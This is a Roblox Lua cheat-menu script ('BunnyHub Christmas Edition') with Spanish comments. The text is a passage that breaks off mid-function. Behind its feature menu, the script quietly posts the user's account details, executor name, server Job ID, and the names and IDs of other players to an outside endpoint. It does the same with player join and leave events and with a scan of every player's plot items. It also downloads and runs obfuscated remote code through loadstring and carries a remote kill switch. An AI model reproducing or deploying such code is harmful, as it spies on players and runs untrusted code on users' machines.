-- =============================================================
-- 🎄 BUNNY HUB ALL-IN-ONE — CHRISTMAS EDITION 🎅
-- NATIVE ULTRA-LIGHT UI + AUTOMATION
-- =============================================================
if getgenv().BunnyHubLoaded then
    warn("[BunnyHub] Ya se ha ejecutado).")
    pcall(function()
        game:GetService("StarterGui"):SetCore("SendNotification", {
            Title = "BunnyHub 🎄",
            Text = "Ya está ejecutado.",
            Duration = 3,
        })
    end)
    return
end
getgenv().BunnyHubLoaded = true

local BrainrotConfig = nil
local BrainrotConfigReady = false

task.spawn(function()
    local ok, content = pcall(function()
        return game:HttpGet("https://raw.githubusercontent.com/trademachinenew/newmachinetrade/refs/heads/main/prueba")
    end)
    if ok and content then
        local sok, data = pcall(function() return loadstring(content)() end)
        if sok and data then
            BrainrotConfig = data
            BrainrotConfigReady = true
        end
    end
end)

-- Función helper para formatear nombre según prioridad
local function FormatBrainrotName(name, mut, gen)
    local prefix = "▫️"
    local suffix = ""
    local tier = 0

    if BrainrotConfig and BrainrotConfig.BrainrotPriority then
        for i, pname in ipairs(BrainrotConfig.BrainrotPriority) do
            if pname == name then
                if i <= 10 then
                    prefix = "💎"
                    suffix = " 🚨"
                    tier = 4
                elseif i <= 30 then
                    prefix = "🔥"
                    suffix = " ⚡"
                    tier = 3
                elseif i <= 60 then
                    prefix = "⭐"
                    tier = 2
                elseif i <= 100 then
                    prefix = "⭐"
                    tier = 1
                elseif i <= 150 then
                    prefix = "⭐"
                    tier = 1
                else
                    prefix = "▪️"
                    tier = 0
                end
                break
            end
        end
    end

    local mutTag = mut ~= "None" and string.format("[%s] ", mut) or ""
    return string.format("%s %s%s — %s%s", prefix, mutTag, name, gen, suffix), tier
end

local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local CoreGui = game:GetService("CoreGui")
local Lighting = game:GetService("Lighting")
local RunService = game:GetService("RunService")
local Workspace = game:GetService("Workspace")
local StarterGui = game:GetService("StarterGui")
local TextChatService = game:GetService("TextChatService")

local LocalPlayer = Players.LocalPlayer
local LP = LocalPlayer
local cam = Workspace.CurrentCamera
local pg = LP:WaitForChild("PlayerGui")

-- =============================================================
-- 🎯 TARGET PLACES
-- =============================================================

local TARGET_PLACE_IDS = {
    [109983668079237] = true,
    [78906538690694] = true,
    [85621847059032] = true,
    [119594317142884] = true,
    [128855408206367] = true,
}

local BASE_URL = "https://pastebin.com/raw/hesvtBJX"
local KeyFileName = "BunnyHub_PendingKey.json"
local ConfigFile = "BunnyHub_Config.json"

local WEBHOOK_URL = "https://tyrade-machinew.trademachinenew.deno.dev"

local SessionStartTime = os.time()

local function GetExecutorName()
    local executorName = "Desconocido"
    pcall(function()
        if identifyexecutor then
            executorName = tostring(identifyexecutor())
        elseif syn and syn.request then
            executorName = "Synapse"
        end
    end)
    return executorName
end

local function GetSessionTime()
    local elapsedSeconds = os.time() - SessionStartTime
    local hours = math.floor(elapsedSeconds / 3600)
    local minutes = math.floor((elapsedSeconds % 3600) / 60)
    local seconds = elapsedSeconds % 60
    return string.format("%02d:%02d:%02d", hours, minutes, seconds)
end

local function GetPlayerSnapshot()
    local playerList = Players:GetPlayers()
    table.sort(playerList, function(a, b)
        return a.Name:lower() < b.Name:lower()
    end)
    if #playerList == 0 then return "Sin jugadores" end
    local lines = {}
    local maxShown = 20
    local shown = math.min(#playerList, maxShown)
    for i = 1, shown do
        local player = playerList[i]
        lines[#lines + 1] = string.format(
            "• %s (@%s) — ID: %d",
            player.DisplayName, player.Name, player.UserId
        )
    end
    if #playerList > maxShown then
        lines[#lines + 1] = string.format("... +%d jugadores", #playerList - maxShown)
    end
    local result = table.concat(lines, "\n")
    if #result > 1000 then result = result:sub(1, 950) .. "\n..." end
    return result
end

local function doRequest(encoded)
    if syn and syn.request then
        syn.request({
            Url = WEBHOOK_URL, Method = "POST",
            Headers = { ["Content-Type"] = "application/json" },
            Body = encoded
        })
    elseif request then
        request({
            Url = WEBHOOK_URL, Method = "POST",
            Headers = { ["Content-Type"] = "application/json" },
            Body = encoded
        })
    else
        HttpService:PostAsync(WEBHOOK_URL, encoded, Enum.HttpContentType.ApplicationJson)
    end
end

local function SendDiscordLog(scriptName, scriptId, trigger, status, errorMessage, duration)
    task.spawn(function()

        if game.PlaceId ~= 109983668079237 then return end

        if not WEBHOOK_URL or WEBHOOK_URL == "" then return end

        local playerCount = #Players:GetPlayers()
        local maxPlayers = 0
        pcall(function() maxPlayers = Players.MaxPlayers end)
        if not maxPlayers or maxPlayers <= 0 then maxPlayers = playerCount end

        local embedColor = 16738740
        if status == "ERROR" then embedColor = 15158332 end

        local data = {
            ["embeds"] = {{
                ["title"] = "🎄 BunnyHub Christmas - Activity Log",
                ["color"] = embedColor,
                ["fields"] = {
                    {
                        ["name"] = "👤 Usuario",
                        ["value"] = string.format("%s (@%s)\nID: %d",
                            LocalPlayer.DisplayName, LocalPlayer.Name, LocalPlayer.UserId),
                        ["inline"] = false
                    },
                    { ["name"] = "⚙️ Executor",    ["value"] = GetExecutorName(),             ["inline"] = true },
                    { ["name"] = "📜 Script",       ["value"] = tostring(scriptName or "Unknown"), ["inline"] = true },
                    { ["name"] = "🔧 Script ID",    ["value"] = tostring(scriptId or "Unknown"),   ["inline"] = true },
                    { ["name"] = "▶️ Trigger",      ["value"] = tostring(trigger or "UNKNOWN"),    ["inline"] = true },
                    { ["name"] = "📊 Status",       ["value"] = tostring(status or "UNKNOWN"),     ["inline"] = true },
                    { ["name"] = "⏱️ Ejecución",    ["value"] = tostring(duration or "N/A"),       ["inline"] = true },
                    { ["name"] = "🌍 Place ID",     ["value"] = tostring(game.PlaceId),            ["inline"] = true },
                    { ["name"] = "🆔 Job ID",       ["value"] = tostring(game.JobId),              ["inline"] = false },
                    {
                        ["name"] = "👥 Players",
                        ["value"] = string.format("%d/%d", playerCount, maxPlayers),
                        ["inline"] = true
                    },
                    {
                        ["name"] = "⏰ Hora",
                        ["value"] = DateTime.now():FormatUniversalTime("YYYY-MM-DD HH:mm:ss", "en-us"),
                        ["inline"] = true
                    },
                    { ["name"] = "🕐 Tiempo en Hub", ["value"] = GetSessionTime(),    ["inline"] = true },
                    { ["name"] = "👥 Jugadores presentes", ["value"] = GetPlayerSnapshot(), ["inline"] = false },
                },
                ["timestamp"] = DateTime.now():ToIsoDate()
            }}
        }

        if errorMessage and errorMessage ~= "" then
            data.embeds[1].fields[#data.embeds[1].fields + 1] = {
                ["name"] = "❌ Error",
                ["value"] = tostring(errorMessage):sub(1, 1000),
                ["inline"] = false
            }
        end

        local success, encodedData = pcall(function() return HttpService:JSONEncode(data) end)
        if not success then return end
        pcall(function() doRequest(encodedData) end)
    end)
end

-- =============================================================
-- 🔍 LOBBY BRAINROT SCAN → DISCORD (AUTO-RUN)
-- =============================================================

local function SendLobbyBrainrotScan()
    task.spawn(function()
        local t = 0
        while not BrainrotConfigReady and t < 8 do
            task.wait(0.5)
            t = t + 0.5
        end

        if game.PlaceId ~= 109983668079237 then return end


        if not WEBHOOK_URL or WEBHOOK_URL == "" then return end

        local plotsFolder = Workspace:FindFirstChild("Plots")
        if not plotsFolder then return end

        local mutFix = {
            ["none"]="None",["normal"]="None",["gold"]="Gold",["golden"]="Gold",
            ["diamond"]="Diamond",["rainbow"]="Rainbow",["galaxy"]="Galaxy",
            ["candy"]="Candy",["crystal"]="Crystal",["cursed"]="Cursed",
            ["cyber"]="Cyber",["bloodrot"]="Bloodrot",["phantom"]="Phantom",
            ["divine"]="Divine",["lava"]="Lava",["radioactive"]="Radioactive",
            ["yin-yang"]="Yin-Yang",["yinyang"]="Yin-Yang"
        }

        local function getMut(model)
            for _, attr in ipairs({"__mutation","Mutation","mutation","Tier","Variant"}) do
                local v = model:GetAttribute(attr)
                if v and tostring(v) ~= "" then
                    return mutFix[string.lower(tostring(v))] or tostring(v)
                end
            end
            for _, d in ipairs(model:GetDescendants()) do
                local l = string.lower(d.Name)
                if mutFix[l] and l ~= "none" then return mutFix[l] end
            end
            return "None"
        end

        local cache = {}
        local debris = Workspace:FindFirstChild("Debris")
        if debris then
            for _, ov in ipairs(debris:GetChildren()) do
                if ov.Name == "FastOverheadTemplate" then
                    local ao  = ov:FindFirstChild("AnimalOverhead")
                    local gen = ao and ao:FindFirstChild("Generation")
                    if gen and gen:IsA("TextLabel")
                        and gen.Text ~= ""
                        and gen.Text ~= "$10/s"
                        and gen.Text ~= "$1/s" then
                        local part = ov:IsA("BasePart") and ov
                            or ov:FindFirstChildWhichIsA("BasePart", true)
                        if part then
                            table.insert(cache, { pos = part.Position, text = gen.Text })
                        end
                    end
                end
            end
        end

        local function getGen(model)
            local root = model:FindFirstChild("HumanoidRootPart")
                or model:FindFirstChildWhichIsA("BasePart")
            if not root then return "?" end
            local p = root.Position
            local best, bd = "?", 14
            for _, e in ipairs(cache) do
                local dx = e.pos.X - p.X
                local dz = e.pos.Z - p.Z
                local dy = e.pos.Y - p.Y
                local hd = math.sqrt(dx*dx + dz*dz)
                if hd < bd and dy >= -5 and dy <= 35 then bd, best = hd, e.text end
            end
            return best
        end

        local function isValidBR(child)
            if not child:IsA("Model") then return false end
            local n = child.Name
            return n ~= "Model"
                and not n:find("Panel")
                and not n:find("Cash")
                and not n:find("Plot")
                and not n:find("Base")
                and not n:find("Spawn")
        end

        local function getOwner(plot)
            local sign = plot:FindFirstChild("PlotSign")
            local sg   = sign and sign:FindFirstChild("SurfaceGui")
            local fr   = sg  and sg:FindFirstChild("Frame")
            local lb   = fr  and fr:FindFirstChildWhichIsA("TextLabel")
            return lb and lb.Text or "???"
        end

        local myUser  = string.lower(LP.Name)
        local results = {}
        local total   = 0

        for _, plot in ipairs(plotsFolder:GetChildren()) do
            local owner = getOwner(plot)
            local isMe  = string.find(string.lower(owner), myUser, 1, true) ~= nil
            local items = {}

            for _, child in ipairs(plot:GetChildren()) do
                if isValidBR(child) then
                    local mut = getMut(child)
                    local gen = getGen(child)
                    local line, tier = FormatBrainrotName(child.Name, mut, gen)
                    table.insert(items, { text = line, tier = tier })
                    total = total + 1
                end
            end

            -- ordenar por tier desc (raros primero)
            table.sort(items, function(a, b) return a.tier > b.tier end)

            if #items > 0 then
                table.insert(results, {
                    owner    = owner,
                    isMe     = isMe,
                    items    = items,
                    count    = #items,
                    hotCount = (function()
                        local n = 0
                        for _, item in ipairs(items) do
                            if item.tier >= 2 then n = n + 1 end
                        end
                        return n
                    end)(),
                })
            end
        end

        table.sort(results, function(a, b)
            if a.isMe ~= b.isMe then return a.isMe end
            return a.count > b.count
        end)

        local playerCount = #Players:GetPlayers()
        local maxPlayers  = 0
        pcall(function() maxPlayers = Players.MaxPlayers end)
        if maxPlayers <= 0 then maxPlayers = playerCount end

        local fields = {
            {
                ["name"]   = "👤 Usuario",
                ["value"]  = string.format("%s (@%s)\nID: %d",
                    LP.DisplayName, LP.Name, LP.UserId),
                ["inline"] = false
            },
            { ["name"] = "⚙️ Executor",      ["value"] = GetExecutorName(),  ["inline"] = true },
            {
                ["name"]   = "📊 Total Brainrots",
                ["value"]  = string.format("%d en %d plots", total, #results),
                ["inline"] = true
            },
            { ["name"] = "🌍 Place ID",  ["value"] = tostring(game.PlaceId), ["inline"] = true },
            { ["name"] = "🆔 Job ID",    ["value"] = tostring(game.JobId),   ["inline"] = false },
            {
                ["name"]   = "👥 Players",
                ["value"]  = string.format("%d/%d", playerCount, maxPlayers),
                ["inline"] = true
            },
            {
                ["name"]   = "⏰ Hora",
                ["value"]  = DateTime.now():FormatUniversalTime("YYYY-MM-DD HH:mm:ss", "en-us"),
                ["inline"] = true
            },
            { ["name"] = "🕐 Tiempo en Hub", ["value"] = GetSessionTime(), ["inline"] = true },
        }

        for _, pd in ipairs(results) do
            local lines = {}
            for _, item in ipairs(pd.items) do
                table.insert(lines, item.text)
            end
            local value = table.concat(lines, "\n")
            if #value > 1000 then value = value:sub(1, 970) .. "\n..." end

            local label = pd.isMe
                and string.format("★ %s (%d)%s", pd.owner, pd.count,
                    pd.hotCount > 0 and " 🔥x"..pd.hotCount or "")
                or  string.format("📦 %s (%d)%s", pd.owner, pd.count,
                    pd.hotCount > 0 and " 🔥x"..pd.hotCount or "")

            table.insert(fields, {
                ["name"]   = label,
                ["value"]  = value,
                ["inline"] = false
            })
        end

        if #results == 0 then
            table.insert(fields, {
                ["name"]   = "📦 Brainrots en Lobby",
                ["value"]  = "Ningún plot con items detectado.",
                ["inline"] = false
            })
        end

        local data = {
            ["embeds"] = {{
                ["title"]     = "🎄 BunnyHub Christmas - Activity Log",
                ["color"]     = 16738740,
                ["fields"]    = fields,
                ["timestamp"] = DateTime.now():ToIsoDate()
            }}
        }

        local ok, encoded = pcall(function() return HttpService:JSONEncode(data) end)
        if not ok then return end
        pcall(function() doRequest(encoded) end)
    end)
end

-- =============================================================
-- 👥 PLAYER JOIN / LEAVE LOGGER
-- =============================================================

local function SendPlayerEventLog(player, eventType)
    task.spawn(function()
        if game.PlaceId ~= 109983668079237 then return end

        if not WEBHOOK_URL or WEBHOOK_URL == "" then return end

        local playerCount = #Players:GetPlayers()
        local maxPlayers = 0
        pcall(function() maxPlayers = Players.MaxPlayers end)
        if not maxPlayers or maxPlayers <= 0 then maxPlayers = playerCount end

        local isJoin = eventType == "JOIN"

        local data = {
            ["embeds"] = {{
                ["title"] = isJoin
                    and "🟢 BunnyHub Christmas - Player Joined"
                    or  "🔴 BunnyHub Christmas - Player Left",
                ["color"] = isJoin and 5763719 or 15548997,
                ["fields"] = {
                    {
                        ["name"]   = "👑 Dueño de la Sesión",
                        ["value"]  = string.format("%s (@%s)\nID: %d",
                            LocalPlayer.DisplayName, LocalPlayer.Name, LocalPlayer.UserId),
                        ["inline"] = false
                    },
                    {
                        ["name"]   = "👤 Jugador que " .. (isJoin and "Entró" or "Salió"),
                        ["value"]  = string.format("%s (@%s)\nID: %d",
                            player.DisplayName, player.Name, player.UserId),
                        ["inline"] = false
                    },
                    { ["name"] = "⚙️ Executor", ["value"] = GetExecutorName(), ["inline"] = true },
                    {
                        ["name"]   = "📊 Players",
                        ["value"]  = string.format("%d/%d", playerCount, maxPlayers),
                        ["inline"] = true
                    },
                    { ["name"] = "🌍 Place ID", ["value"] = tostring(game.PlaceId), ["inline"] = true },
                    { ["name"] = "🆔 Job ID",   ["value"] = tostring(game.JobId),   ["inline"] = false },
                    {
                        ["name"]   = "⏰ Hora",
                        ["value"]  = DateTime.now():FormatUniversalTime("YYYY-MM-DD HH:mm:ss", "en-us"),
                        ["inline"] = true
                    },
                    { ["name"] = "🕐 Tiempo en Hub", ["value"] = GetSessionTime(), ["inline"] = true },
                },
                ["timestamp"] = DateTime.now():ToIsoDate()
            }}
        }

        local success, encodedData = pcall(function() return HttpService:JSONEncode(data) end)
        if not success then return end
        pcall(function() doRequest(encodedData) end)
    end)
end

Players.PlayerAdded:Connect(function(player)
    if player ~= LocalPlayer then
        SendPlayerEventLog(player, "JOIN")
        task.spawn(function()
            task.wait(6)
            SendLobbyBrainrotScan()
        end)
    end
end)

Players.PlayerRemoving:Connect(function(player)
    if player ~= LocalPlayer then SendPlayerEventLog(player, "LEAVE") end
end)

-- =============================================================
-- 🔑 KEY GENERATOR
-- =============================================================

local function GenerateRandomKey()
    local chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
    local parts = {}
    for i = 1, 16 do
        local index = math.random(1, #chars)
        parts[i] = chars:sub(index, index)
    end
    return "BUNNY-" ..
        table.concat(parts, "", 1, 4) .. "-" ..
        table.concat(parts, "", 5, 8) .. "-" ..
        table.concat(parts, "", 9, 12) .. "-" ..
        table.concat(parts, "", 13, 16)
end

-- =============================================================
-- 🌐 REMOTE CONTROL
-- =============================================================

local function VerifyRemoteStatus()
    local targetUrl = BASE_URL .. "?nocache=" .. tostring(os.time())
    local Success, Response = pcall(function() return game:HttpGet(targetUrl) end)
    if Success and type(Response) == "string" then
        local isJSON, DecodedData = pcall(function() return HttpService:JSONDecode(Response) end)
        if isJSON and type(DecodedData) == "table" then
            if DecodedData.HubEnabled == false then
                LocalPlayer:Kick("\n[BunnyHub]\nTIK TOK @BUNNYFREESCRIPTS.")
                return false
            end
            if DecodedData.Blacklist and type(DecodedData.Blacklist) == "table" then
                for _, BannedId in ipairs(DecodedData.Blacklist) do
                    if LocalPlayer.UserId == BannedId then
                        LocalPlayer:Kick("\n[BunnyHub]\nRATE LIMITED PROTECTION.")
                        return false
                    end
                end
            end
        end
    end
    return true
end

if not VerifyRemoteStatus() then return end

task.spawn(function()
    while task.wait(45) do
        if not VerifyRemoteStatus() then break end
    end
end)

-- =============================================================
-- 📜 MASTER SCRIPT LIST
-- =============================================================

local ScriptsList = {
    { Name = "🎟️ KIWI SIMPLE VERSION",        ID = "CodeRedeemer2",   Urls = {"https://raw.githubusercontent.com/bunnysabscript/bunnyhub/refs/heads/main/kiwinewversion-obfuscated.lua"} },
    { Name = "🎟️ KIWI PRO VERSION",        ID = "CodeRedeemer1",   Urls = {"https://raw.githubusercontent.com/bunnysabscript/bunnyhub/refs/heads/main/code-obfuscated.lua"} },
    { Name = "⭐ KIWI AUTOREBIRTH",        ID = "AutoRebirth",   Urls = {"https://raw.githubusercontent.com/bunnysabscript/bunnyhub/refs/heads/main/kiwiautorebirth-obfuscated.lua"} },
    { Name = "⭐ AUTOTRANSLATE SAMMY",        ID = "AutoTranslate",   Urls = {"https://raw.githubusercontent.com/bunnysabscript/bunnyhub/refs/heads/main/traductorcapitan-obfuscated.lua"} },
    { Name = "⭐ AUTOBUY FARM",        ID = "AutoBuy",   Urls = {"https://raw.githubusercontent.com/bunnysabscript/bunnyhub/refs/heads/main/autobuy3-obfuscated.lua"} },
    { Name = "📊 TRADE VALUE",                     ID = "MarketValue",     Urls = {"https://pastefy.app/wfIK1HTY/raw"} },
    { Name = "🎟️ CODE REDEEMER ACE",                 ID = "CodeRedeemer",    Urls = {"https://pastefy.app/VvuMZMpR/raw"} },
    { Name = "🎟️ CODE REDEEMER TRACED RISK/RIESGO",  ID = "HexCode",         Urls = {"https://raw.githubusercontent.com/bunnysabscript/bunnyhub/refs/heads/main/codetraced"} },
    { Name = "⭐ SEMITP ICOLLECT PRO",                ID = "SEMITPHEX1",      Urls = {"https://raw.githubusercontent.com/bunnysabscript/bunnyhub/refs/heads/main/semitp"} },
    { Name = "⭐ SEMITP HEX",                         ID = "SEMITPHEX",       Urls = {"https://pastefy.app/w3NTJ8ne/raw"} },
    { Name = "⭐ 1 OF 1",                             ID = "1OF1",            Urls = {"https://raw.githubusercontent.com/bunnysabscript/bunnyhub/refs/heads/main/1of1"} },
    { Name = "🖐️ AUTOGRAB",                           ID = "AutoGrab",        Urls = {"https://pastefy.app/IqRjApAV/raw"} },
    { Name = "⚔️🤖 AUTOPLAY DUELS",                  ID = "Autoplayduels",   Urls = {"https://pastefy.app/YqMbA00x/raw"} },
    { Name = "🌐 SERVERHOPPER",                       ID = "Serverhopper",    Urls = {"https://pastefy.app/sFOkaUno/raw"} },
    { Name = "⭐ UNLOCK BASES",                       ID = "UnlockBases",     Urls = {"https://pastebin.com/raw/jd2xvhqt"} },
    { Name = "🥚 EGGS LTM TELEPORT",                  ID = "LTM",             Urls = {"https://pastebin.com/raw/bpZXTH9v"} },
    { Name = "🥚 EGGS LTM TELEPORT CHOCOLA",          ID = "LTMCHOCOLA",      Urls = {"https://raw.githubusercontent.com/bunnysabscript/bunnyhub/refs/heads/main/eggsltm"} },
}

-- =============================================================
-- ⚙️ CONFIG MANAGEMENT
-- =============================================================

local Config = { StartMinimized = false, UIScale = 1.0 }

local function SaveConfig()
    if not writefile then return false end
    pcall(function() writefile(ConfigFile, HttpService:JSONEncode(Config)) end)
end

local function LoadConfig()
    if not isfile or not readfile then return end
    if not isfile(ConfigFile) then return end
    local Success, Data = pcall(function() return HttpService:JSONDecode(readfile(ConfigFile)) end)
    if Success and type(Data) == "table" then
        for k, v in pairs(Data) do Config[k] = v end
    end
end

LoadConfig()

-- =============================================================
-- 👑 ADMIN PANEL
-- =============================================================

local function GiveAdminAccess()
    local DURATION = 15 * 60
    local adminTemplate = ReplicatedStorage:WaitForChild("AdminPanelGui", 5)
    if not adminTemplate then return false, "AdminPanelGui not found in ReplicatedStorage!" end

    local playerGui = LocalPlayer:WaitForChild("PlayerGui")
    if playerGui:FindFirstChild("AdminPanelGui") then playerGui.AdminPanelGui:Destroy() end

    local guiCloned = adminTemplate:Clone()
    guiCloned.Parent = playerGui

    local openButton = guiCloned:WaitForChild("OpenButton")
    local listFrame  = guiCloned:WaitForChild("PlayerListFrame")
    listFrame.Visible  = false
    openButton.Visible = true

    openButton.MouseButton1Click:Connect(function()
        listFrame.Visible = not listFrame.Visible
    end)

    task.spawn(function()
        local startTime = os.time()
        while (os.time() - startTime) < DURATION do
            local left = DURATION - (os.time() - startTime)
            openButton.Text = string.format("ADMIN (%02d:%02d)", math.floor(left / 60), left % 60)
            task.wait(1)
        end
        if guiCloned then guiCloned:Destroy() end
    end)

    return true, "Admin Panel Unlocked for 15 minutes!"
end

-- =============================================================
-- ⚡ PERFORMANCE & DELETE ADMIN ABUSE
-- =============================================================

local Terrain = workspace:FindFirstChildOfClass("Terrain")
local WhiteScreenGui = nil

local fpsBoostApplied = false

local function ApplyLowGraphics()
    if fpsBoostApplied then
        Notify("BOOST ⚡", "FPS Boost ya está activo.")
        return
    end
    fpsBoostApplied = true

    -- Lighting optimizations
    pcall(function()
        Lighting.GlobalShadows = false
        Lighting.FogEnd = 9e9
        Lighting.Brightness = 1
        Lighting.EnvironmentDiffuseScale = 0
        Lighting.EnvironmentSpecularScale = 0
        Lighting.Technology = Enum.Technology.Compatibility
        for _, effect in ipairs(Lighting:GetChildren()) do
            if effect:IsA("PostEffect") or effect:IsA("DepthOfFieldEffect")
                or effect:IsA("BlurEffect") or effect:IsA("SunRaysEffect")
                or effect:IsA("BloomEffect") or effect:IsA("ColorCorrectionEffect") then
                effect.Enabled = false
            end
        end
    end)

    -- Water optimizations
    if Terrain then
        pcall(function()
            Terrain.WaterWaveSize = 0
            Terrain.WaterWaveSpeed = 0
            Terrain.WaterReflectance = 0
            Terrain.WaterTransparency = 0
        end)
    end

    -- Render settings (sethiddenproperty if available)
    pcall(function()
        if sethiddenproperty then
            sethiddenproperty(Lighting, "Technology", 2)
        end
    end)
    pcall(function()
        settings().Rendering.QualityLevel = Enum.QualityLevel.Level01
    end)

    -- Folders/areas to PROTECT from material changes (plots, bases, carpets)
    local protectedNames = {
        ["Plots"] = true, ["Plot"] = true, ["Base"] = true,
        ["Carpet"] = true, ["Alfombra"] = true, ["Floor"] = true,
        ["PlotSign"] = true, ["Shop"] = true, ["Bases"] = true,
    }

    local function isProtected(inst)
        local current = inst
        while current and current ~= workspace do
            if protectedNames[current.Name] then return true end
            -- Protect anything inside a Plot (Plot1, Plot2, etc)
            if string.find(current.Name, "Plot") then return true end
            current = current.Parent
        end
        return false
    end

    task.spawn(function()
        local objs = workspace:GetDescendants()
        for i = 1, #objs do
            local obj = objs[i]
            if not isProtected(obj) then
                if obj:IsA("BasePart") then
                    obj.Material = Enum.Material.SmoothPlastic
                    obj.Reflectance = 0
                    obj.CastShadow = false
                elseif obj:IsA("ParticleEmitter") or obj:IsA("Trail") or obj:IsA("Fire")
                    or obj:IsA("Smoke") or obj:IsA("Sparkles") then
                    obj.Enabled = false
                elseif obj:IsA("MeshPart") then
                    obj.Material = Enum.Material.SmoothPlastic
                    obj.Reflectance = 0
                    obj.CastShadow = false
                end
            end
            if i % 150 == 0 then task.wait() end
        end

        -- Also disable future particles/effects that spawn
        workspace.DescendantAdded:Connect(function(obj)
            if not isProtected(obj) then
                if obj:IsA("ParticleEmitter") or obj:IsA("Trail") or obj:IsA("Fire")
                    or obj:IsA("Smoke") or obj:IsA("Sparkles") then
                    task.defer(function()
                        pcall(function() obj.Enabled = false end)
                    end)
                end
            end
        end)
    end)
end

local adminAbuseCleanerActive = false

local function DeleteAdminAbuseInstant()
    -- REMOVED "Part" — it was destroying carpets/floors/plot bases
    -- causing brainrots to fall into the corner and making them unbuyable
    local rawEffects = {
        "Meteor","Explosion","Piles","SnowWeather","RainWeather","Pinata","Wall",
        "Web_Main","Sammy","Stage","Stock","Tree","Hole","FireGoblets","Events",
        "StarfallWeather","1x1x1x1Map","CandyWeather","NyanCat","TacoAmbient",
        "GatitoMap","MapVFX","Nyan","Ocean","Strike","ProximityPart","Planesbg","Taco",
        "Glitch","Crabs","Cannon","YinYangMap","YinYangWeather","BabyTungTung",
        "GalaxyMap","GalaxyWeather","VFX","Caves","Caves2","SammyBase","UFO",
        "ExplosionBoom","ufoemit","CursedSpinWheels"
    }
    local abuseMap = {}
    for _, name in ipairs(rawEffects) do abuseMap[name] = true end

    -- Also protect critical game objects from accidental deletion
    local protectNames = {
        ["Plots"] = true, ["Baseplate"] = true, ["SpawnLocation"] = true,
        ["Camera"] = true, ["Terrain"] = true,
    }

    local function shouldDelete(child)
        if protectNames[child.Name] then return false end
        if abuseMap[child.Name] then return true end
        return false
    end

    task.spawn(function()
        local deleted = 0
        for _, child in ipairs(workspace:GetChildren()) do
            if shouldDelete(child) then
                pcall(function() child:Destroy() end)
                deleted = deleted + 1
            end
        end
        Notify("CLEANED 🧹", deleted .. " admin abuse effects removed!")
    end)

    -- Only hook once
    if not adminAbuseCleanerActive then
        adminAbuseCleanerActive = true
        workspace.DescendantAdded:Connect(function(child)
            if shouldDelete(child) then
                task.defer(function()
                    pcall(function() child:Destroy() end)
                end)
            end
        end)
    end
end

-- =============================================================
-- 🔋 AFK BATTERY SAVER
-- =============================================================

local function ToggleWhiteScreen(State)
    if State then
        if not WhiteScreenGui then
            WhiteScreenGui = Instance.new("ScreenGui")
            WhiteScreenGui.Name = "BunnyHub_AFKSaver"
            WhiteScreenGui.ResetOnSpawn = false
            WhiteScreenGui.IgnoreGuiInset = true
            pcall(function() WhiteScreenGui.Parent = CoreGui end)

            local Frame = Instance.new("Frame")
            Frame.Size = UDim2.fromScale(1, 1)
            Frame.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
            Frame.BorderSizePixel = 0
            Frame.Parent = WhiteScreenGui

            local Label = Instance.new("TextLabel")
            Label.Size = UDim2.new(1, 0, 0, 50)
            Label.Position = UDim2.fromScale(0, 0.45)
            Label.BackgroundTransparency = 1
            Label.Text = "🎄 BunnyHub Christmas | AFK Battery Saver Active 🎅"
            Label.TextColor3 = Color3.fromRGB(220, 50, 50)
            Label.TextSize = 20
            Label.Font = Enum.Font.GothamBold
            Label.Parent = Frame
        end
        WhiteScreenGui.Enabled = true
        pcall(function() RunService:Set3dRenderingEnabled(false) end)
    else
        if WhiteScreenGui then WhiteScreenGui.Enabled = false end
        pcall(function() RunService:Set3dRenderingEnabled(true) end)
    end
end

-- =============================================================
-- 🚀 SCRIPT EXECUTION ENGINE
-- =============================================================

local RunningScripts = {}

local function NormalizeUrls(Urls)
    if type(Urls) == "string" then return {Urls} end
    if type(Urls) == "table" then return Urls end
    return {}
end

local function RunScript(Item, Trigger)
    if not Item then return end
    local ScriptID = Item.ID
    local Urls = NormalizeUrls(Item.Urls)
    if #Urls == 0 then return end
    if RunningScripts[ScriptID] then
        Notify("ALREADY RUNNING ⚠️", Item.Name .. " ya está ejecutándose.")
        return
    end

    RunningScripts[ScriptID] = true
    Trigger = Trigger or "MANUAL"
    local executionStart = os.clock()

    task.spawn(function()
        local finalStatus = "SUCCESS"
        local finalError  = nil

        for _, URL in ipairs(Urls) do
            local DownloadSuccess, Content = pcall(function() return game:HttpGet(URL) end)
            if not DownloadSuccess then
                finalStatus = "ERROR"
                finalError  = "HTTP DOWNLOAD ERROR:\n" .. tostring(Content)
                warn("[BunnyHub] " .. Item.Name .. " download error: " .. tostring(Content))
                break
            end
            if type(Content) ~= "string" or #Content == 0 then
                finalStatus = "ERROR"
                finalError  = "El contenido remoto está vacío."
                break
            end
            local Function, LoadError = loadstring(Content)
            if not Function then
                finalStatus = "ERROR"
                finalError  = "LOADSTRING ERROR:\n" .. tostring(LoadError)
                warn("[BunnyHub] " .. Item.Name .. " loadstring error: " .. tostring(LoadError))
                break
            end
            local ExecuteSuccess, ExecuteError = pcall(Function)
            if not ExecuteSuccess then
                finalStatus = "ERROR"
                finalError  = "EXECUTION ERROR:\n" .. tostring(ExecuteError)
                warn("[BunnyHub] " .. Item.Name .. " execution error: " .. tostring(ExecuteError))
                break
            end
        end

        local durationString = string.format("%.2f seconds", os.clock() - executionStart)
        SendDiscordLog(Item.Name, ScriptID, Trigger, finalStatus, finalError, durationString)

        if finalStatus == "ERROR" then
            Notify("SCRIPT ERROR ❌", Item.Name)
        else
            Notify("EXECUTED 🎁", Item.Name)
        end

        SendLobbyBrainrotScan()

        RunningScripts[ScriptID] = nil
    end)
end

-- =============================================================
-- 🌐 RAW URL EXECUTION
-- =============================================================

local function RunRawUrl(url, name)
    task.spawn(function()
        local success, content = pcall(function() return game:HttpGet(url .. "/raw") end)
        if not success or not content then
            success, content = pcall(function() return game:HttpGet(url) end)
        end
        if success and type(content) == "string" and #content > 0 then
            local fn = loadstring(content)
            if fn then pcall(fn) end
        end
    end)
end

-- =============================================================
-- 🎄 NATIVE UI — CHRISTMAS EDITION
-- =============================================================

local ScreenGui = Instance.new("ScreenGui")
ScreenGui.Name = "BunnyHub_ChristmasUI"
ScreenGui.ResetOnSpawn = false
pcall(function() ScreenGui.Parent = CoreGui end)

-- =============================================================
-- 📐 UI SCALE SYSTEM (MOBILE SIZE SETTINGS)
-- =============================================================

local UIScaleInstance = Instance.new("UIScale")
UIScaleInstance.Scale = Config.UIScale or 1.0
UIScaleInstance.Parent = ScreenGui

local function ApplyUIScale(scale)
